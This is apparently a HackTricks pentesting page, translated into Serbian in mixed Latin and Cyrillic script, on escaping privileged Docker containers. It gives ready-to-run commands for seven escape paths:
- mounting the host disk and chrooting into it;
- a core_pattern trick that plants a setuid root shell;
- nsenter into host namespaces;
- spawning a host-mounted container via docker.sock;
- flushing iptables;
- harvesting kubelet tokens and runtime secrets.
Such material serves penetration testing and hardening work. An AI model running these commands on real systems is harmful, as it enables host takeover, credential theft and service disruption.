# <span class="translation-source-anchor" id="escaping-from---privileged-containers"></span>Bekstvo iz kontejnera pokrenutih sa `--privileged`

{{#include ../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="overview"></span>Pregled

Kontejner pokrenut sa `--privileged` nije isto što i običan kontejner sa jednom ili dve dodatne dozvole. U praksi, `--privileged` uklanja ili slabi nekoliko podrazumevanih zaštita okruženja za izvršavanje koje inače sprečavaju radno opterećenje da pristupi opasnim resursima domaćina. Tačan efekat i dalje zavisi od okruženja za izvršavanje i domaćina, ali kod Docker-a je uobičajen rezultat sledeći:

- dodeljuju se sve mogućnosti
- ukidaju se ograničenja cgroup-a za uređaje
- mnogi kernel fajl-sistemi prestaju da se montiraju samo za čitanje
- nestaju podrazumevano maskirane putanje procfs-a
- isključuje se seccomp filtriranje
- isključuje se AppArmor ograničavanje
- isključuje se SELinux izolacija ili se zamenjuje znatno širim oznakama

Važna posledica je da privilegovanom kontejneru obično **nije** potreban suptilan kernel exploit. U mnogim slučajevima može jednostavno direktno da komunicira sa uređajima domaćina, kernel fajl-sistemima dostupnim domaćinu ili interfejsima okruženja za izvršavanje, a zatim da pređe u ljusku domaćina.

## <span class="translation-source-anchor" id="what---privileged-does-not-automatically-change"></span>Šta `--privileged` ne menja automatski

`--privileged` **ne** pridružuje automatski kontejner PID, mrežnom, IPC ili UTS prostoru imena domaćina. Privilegovani kontejner i dalje može imati privatne prostore imena. To znači da je za neke lance bekstva potreban dodatni uslov, kao što je:

- bind mount domaćina
- deljenje PID-a domaćina
- umrežavanje domaćina
- vidljivi uređaji domaćina
- interfejsi proc/sys sa dozvolom za upis

Te uslove je često lako ispuniti u stvarnim pogrešnim konfiguracijama, ali oni su pojmovno odvojeni od samog `--privileged`.

## <span class="translation-source-anchor" id="escape-paths"></span>Načini bekstva

### <span class="translation-source-anchor" id="1-mount-the-host-disk-through-exposed-devices"></span>1. Montiranje diska domaćina preko izloženih uređaja

Privilegovani kontejner obično vidi mnogo više čvorova uređaja u okviru `/dev`. Ako je blokovski uređaj domaćina vidljiv, najjednostavniji način bekstva jeste da ga montirate i izvršite `chroot` u sistem datoteka domaćina:

```bash
ls -l /dev/sd* /dev/vd* /dev/nvme* 2>/dev/null
mkdir -p /mnt/hostdisk
mount /dev/sda1 /mnt/hostdisk 2>/dev/null || mount /dev/vda1 /mnt/hostdisk 2>/dev/null
ls -la /mnt/hostdisk
chroot /mnt/hostdisk /bin/bash 2>/dev/null
```

Ако основна партиција није очигледна, најпре излистајте распоред блок-уређаја:

```bash
fdisk -l 2>/dev/null
blkid 2>/dev/null
debugfs /dev/sda1 2>/dev/null
```

Ако је практичан начин да се постави помоћни програм са setuid дозволама у уписиви монтирани директоријум домаћина, уместо да се користи `chroot`, имајте на уму да не поштују сви системи датотека setuid бит. Брза провера могућности на страни домаћина изгледа овако:

```bash
mount | grep -v "nosuid"
```

Ово је корисно јер су уписиве путање на системима датотека са опцијом `nosuid` знатно мање занимљиве за класичне поступке типа „остави setuid љуску и покрени је касније“.

Злоупотребљене ослабљене заштите су:

- потпун приступ уређајима
- широк скуп могућности, нарочито `CAP_SYS_ADMIN`

Повезане странице:

{{#ref}}
protections/capabilities.md
{{#endref}}

{{#ref}}
protections/namespaces/mount-namespace.md
{{#endref}}

### <span class="translation-source-anchor" id="2-mount-or-reuse-a-host-bind-mount-and-chroot"></span>2. Монтирајте или поново употребите монтирање повезивањем директоријума домаћина и `chroot`

Ако је коренски систем датотека домаћина већ монтиран унутар контејнера или ако контејнер може да креира неопходна монтирања зато што има привилегован приступ, до љуске домаћина често вас дели само један `chroot`:

```bash
mount | grep -E ' /host| /mnt| /rootfs'
ls -la /host 2>/dev/null
chroot /host /bin/bash 2>/dev/null || /host/bin/bash -p
```

Ако не постоји монтирање коренског директоријума домаћина повезивањем директоријума, али је складишту домаћина могуће приступити, направите га:

```bash
mkdir -p /tmp/host
mount --bind / /tmp/host
chroot /tmp/host /bin/bash 2>/dev/null
```

Овај пут злоупотребљава:

- ослабљена ограничења монтирања
- потпун скуп могућности
- недостатак MAC ограничења

Повезане странице:

{{#ref}}
protections/namespaces/mount-namespace.md
{{#endref}}

{{#ref}}
protections/capabilities.md
{{#endref}}

{{#ref}}
protections/apparmor.md
{{#endref}}

{{#ref}}
protections/selinux.md
{{#endref}}

### <span class="translation-source-anchor" id="3-abuse-writable-procsys-or-sys"></span>3. Злоупотребите уписиви `/proc/sys` или `/sys`

Једна од главних последица опције `--privileged` јесте знатно слабија заштита procfs-а и sysfs-а. Тиме могу постати доступни интерфејси језгра окренути домаћину, који су обично скривени или монтирани само за читање.

Класичан пример је `core_pattern`:<sup>[[1]](#references)</sup>

```bash
[ -w /proc/sys/kernel/core_pattern ] || exit 1
overlay=$(mount | sed -n 's/.*upperdir=\([^,]*\).*/\1/p' | head -n1)
cat <<'EOF' > /shell.sh
#!/bin/sh
cp /bin/sh /tmp/rootsh
chmod u+s /tmp/rootsh
EOF
chmod +x /shell.sh
echo "|$overlay/shell.sh" > /proc/sys/kernel/core_pattern
cat <<'EOF' > /tmp/crash.c
int main(void) {
  char buf[1];
  for (int i = 0; i < 100; i++) buf[i] = 1;
  return 0;
}
EOF
gcc /tmp/crash.c -o /tmp/crash
/tmp/crash
ls -l /tmp/rootsh
```

Остале вредне путање су:

```bash
cat /proc/sys/kernel/modprobe 2>/dev/null
cat /proc/sys/fs/binfmt_misc/status 2>/dev/null
find /proc/sys -maxdepth 3 -writable 2>/dev/null | head -n 50
find /sys -maxdepth 4 -writable 2>/dev/null | head -n 50
```

Овај пут злоупотребљава:

- недостајуће маскиране путање
- недостајуће системске путање монтиране само за читање

Повезане странице:

{{#ref}}
protections/masked-paths.md
{{#endref}}

{{#ref}}
protections/read-only-paths.md
{{#endref}}

### <span class="translation-source-anchor" id="4-use-full-capabilities-for-mount--or-namespace-based-escape"></span>4. Искористите пуни скуп могућности за бекство засновано на монтирању или именском простору

Privilegovani kontejner dobija mogućnosti koje se obično uklanjaju iz standardnih kontejnera, uključujući `CAP_SYS_ADMIN`, `CAP_SYS_PTRACE`, `CAP_SYS_MODULE`, `CAP_NET_ADMIN` i mnoge druge. To je često dovoljno da se početno uporište na lokalnom sistemu pretvori u bekstvo na host čim postoji još neka izložena površina.

Jednostavan primer je montiranje dodatnih sistema datoteka i ulazak u imenski prostor:

```bash
capsh --print | grep cap_sys_admin
which nsenter
nsenter -t 1 -m -u -n -i -p sh 2>/dev/null || echo "host namespace entry blocked"
```

Ako se deli i PID hosta, postupak je još kraći:

```bash
ps -ef | head -n 50
nsenter -t 1 -m -u -n -i -p /bin/bash
```

Ovaj način zloupotrebljava:

- podrazumevani skup mogućnosti privilegovanog kontejnera
- opciono deljenje PID-a hosta

Povezane stranice:

{{#ref}}
protections/capabilities.md
{{#endref}}

{{#ref}}
protections/namespaces/pid-namespace.md
{{#endref}}

### <span class="translation-source-anchor" id="5-escape-through-runtime-sockets"></span>5. Bekstvo preko utičnica izvršnog okruženja

Privilegovani kontejner često ima vidljiv pristup stanju ili utičnicama izvršnog okruženja hosta. Ako je dostupna Docker, containerd ili CRI-O utičnica, najjednostavniji pristup je često korišćenje API-ja izvršnog okruženja za pokretanje drugog kontejnera sa pristupom hostu:

```bash
find / -maxdepth 3 \( -name docker.sock -o -name containerd.sock -o -name crio.sock \) 2>/dev/null
docker -H unix:///var/run/docker.sock run --rm -it -v /:/mnt ubuntu chroot /mnt bash 2>/dev/null
```

Za containerd:

```bash
ctr --address /run/containerd/containerd.sock images ls 2>/dev/null
```

Ovaj način zloupotrebljava:

- izloženost privilegovanog izvršnog okruženja
- montiranja hosta povezana korišćenjem samog izvršnog okruženja

Povezane stranice:

{{#ref}}
protections/namespaces/mount-namespace.md
{{#endref}}

{{#ref}}
runtime-api-and-daemon-exposure.md
{{#endref}}

### <span class="translation-source-anchor" id="6-remove-network-isolation-side-effects"></span>6. Uklanjanje posledica mrežne izolacije

`--privileged` sam po sebi ne pridružuje kontejner mrežnom imenskom prostoru hosta, ali ako kontejner ima i `--network=host` ili drugi pristup mreži hosta, čitav mrežni stek može da se menja:

```bash
capsh --print | grep cap_net_admin
ip addr
ip route
iptables -S 2>/dev/null || nft list ruleset 2>/dev/null
ip link set lo down 2>/dev/null
iptables -F 2>/dev/null
```

Ovo ne omogućava uvek direktnu ljusku na hostu, ali može dovesti do uskraćivanja usluge, presretanja saobraćaja ili pristupa servisima za upravljanje dostupnim samo preko loopback interfejsa.

Povezane stranice:

{{#ref}}
protections/capabilities.md
{{#endref}}

{{#ref}}
protections/namespaces/network-namespace.md
{{#endref}}

### <span class="translation-source-anchor" id="7-read-host-secrets-and-runtime-state"></span>7. Čitanje tajni hosta i stanja izvršnog okruženja

Čak i kada direktno bekstvo u ljusku nije odmah moguće, privilegovani kontejneri često imaju dovoljno pristupa za čitanje tajni hosta, stanja kubelet-a, metapodataka izvršnog okruženja i sistema datoteka susednih kontejnera:

```bash
find /var/lib /run /var/run -maxdepth 3 -type f 2>/dev/null | head -n 100
find /var/lib/kubelet -type f -name token 2>/dev/null | head -n 20
find /var/lib/containerd -type f 2>/dev/null | head -n 50
```

Ako je `/var` montiran sa hosta ili su direktorijumi izvršnog okruženja vidljivi, to može biti dovoljno za bočno kretanje ili krađu akreditiva za cloud/Kubernetes, čak i pre dobijanja ljuske na hostu.

Povezane stranice:

{{#ref}}
protections/namespaces/mount-namespace.md
{{#endref}}

{{#ref}}
sensitive-host-mounts.md
{{#endref}}

## <span class="translation-source-anchor" id="checks"></span>Provere

Svrha sledećih komandi je da potvrde koje su grupe načina bekstva iz privilegovanog kontejnera odmah izvodljive.

```bash
capsh --print                                    # Confirm the expanded capability set
mount | grep -E '/proc|/sys| /host| /mnt'        # Check for dangerous kernel filesystems and host binds
ls -l /dev/sd* /dev/vd* /dev/nvme* 2>/dev/null   # Check for host block devices
grep Seccomp /proc/self/status                   # Confirm seccomp is disabled
cat /proc/self/attr/current 2>/dev/null          # Check whether AppArmor/SELinux confinement is gone
find / -maxdepth 3 -name '*.sock' 2>/dev/null    # Look for runtime sockets
```

Šta je ovde zanimljivo:

- pun skup mogućnosti, naročito `CAP_SYS_ADMIN`
- mogućnost upisa u proc/sys
- vidljivi uređaji domaćina
- nedostajuća ograničenja seccomp i MAC
- soketi izvršnog okruženja ili bind montiranja korena domaćina

Bilo šta od toga može biti dovoljno za posteksploataciju. Nekoliko njih zajedno obično znači da je kontejneru, praktično gledano, potrebna samo jedna ili dve komande da bi ugrozio domaćina.

## <span class="translation-source-anchor" id="related-pages"></span>Povezane stranice

{{#ref}}
protections/capabilities.md
{{#endref}}

{{#ref}}
protections/seccomp.md
{{#endref}}

{{#ref}}
protections/apparmor.md
{{#endref}}

{{#ref}}
protections/selinux.md
{{#endref}}

{{#ref}}
protections/masked-paths.md
{{#endref}}

{{#ref}}
protections/read-only-paths.md
{{#endref}}

{{#ref}}
protections/namespaces/mount-namespace.md
{{#endref}}

{{#ref}}
protections/namespaces/pid-namespace.md
{{#endref}}

{{#ref}}
protections/namespaces/network-namespace.md
{{#endref}}

## <span class="translation-source-anchor" id="references"></span>Literatura

- [1] [Bekstvo iz privilegovanih kontejnera iz zabave](https://pwning.systems/posts/escaping-containers-for-fun/)

{{#include ../../../banners/hacktricks-training.md}}
